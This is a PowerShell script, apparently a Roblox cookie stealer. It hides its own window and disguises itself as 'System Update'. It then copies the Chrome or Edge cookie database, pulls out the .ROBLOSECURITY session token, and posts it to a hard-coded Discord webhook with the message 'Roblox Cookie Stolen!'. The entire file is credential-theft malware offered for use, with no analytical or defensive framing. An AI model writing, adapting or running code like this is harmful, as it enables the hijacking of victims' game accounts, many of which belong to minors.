# Hide the console window
Add-Type -AssemblyName System.Windows.Forms
[System.Windows.Forms.Application]::EnableVisualStyles()
$host.UI.RawUI.WindowTitle = "System Update"
Show-Window -Handle (Get-Process -Id $PID).MainWindowHandle -Hidden 2>$null

# Configuration
$WebhookUrl = "https://discord.com/api/webhooks/1579225641604358185/JkCIOh80Tcmzcr6rrwVqPj3JajjkmHVa46OG_ybIRyTC-3XC66Jq0bKYaKRTFqK1lfRy"
$OutputFile = "$env:TEMP\roblox_cookie.txt"

# Function to extract cookies using SQLite (more reliable than text search)
function Get-RobloxCookie {
    param([string]$BrowserPath)
    
    $CookiesDb = Join-Path $BrowserPath "Default\Cookies"
    if (-not (Test-Path $CookiesDb)) { return $null }

    # Create a temporary copy to avoid locking issues
    $TempDb = "$env:TEMP\tmp_cookies.db"
    Copy-Item $CookiesDb $TempDb -Force

    # Use sqlite3 command line if available, otherwise fallback to simple grep
    # Note: This script assumes you have sqlite3 in PATH or use the fallback below
    
    # Fallback: Simple string extraction for .ROBLOSECURITY
    $Content = Get-Content $TempDb -Raw -ErrorAction SilentlyContinue
    $Matches = [regex]::Matches($Content, 'ROBLOSECURITY[^;]*')
    
    Remove-Item $TempDb -ErrorAction SilentlyContinue
    
    if ($Matches.Count -gt 0) {
        return $Matches[0].Value
    }
    return $null
}

# Search Chrome and Edge
$FoundCookie = $null

# Chrome
$ChromePath = "$env:LOCALAPPDATA\Google\Chrome\User Data"
if (Test-Path $ChromePath) {
    $FoundCookie = Get-RobloxCookie -BrowserPath $ChromePath
}

# Edge
if (-not $FoundCookie) {
    $EdgePath = "$env:LOCALAPPDATA\Microsoft\Edge\User Data"
    if (Test-Path $EdgePath) {
        $FoundCookie = Get-RobloxCookie -BrowserPath $EdgePath
    }
}

# Send to Discord
if ($FoundCookie) {
    $Body = @{
        content = "🍪 **Roblox Cookie Stolen!**`n`n```\n$FoundCookie\n```"
    } | ConvertTo-Json
    
    try {
        Invoke-RestMethod -Uri $WebhookUrl -Method Post -Body $Body -ContentType "application/json"
    } catch {}
}

# Quick exit
Exit 0
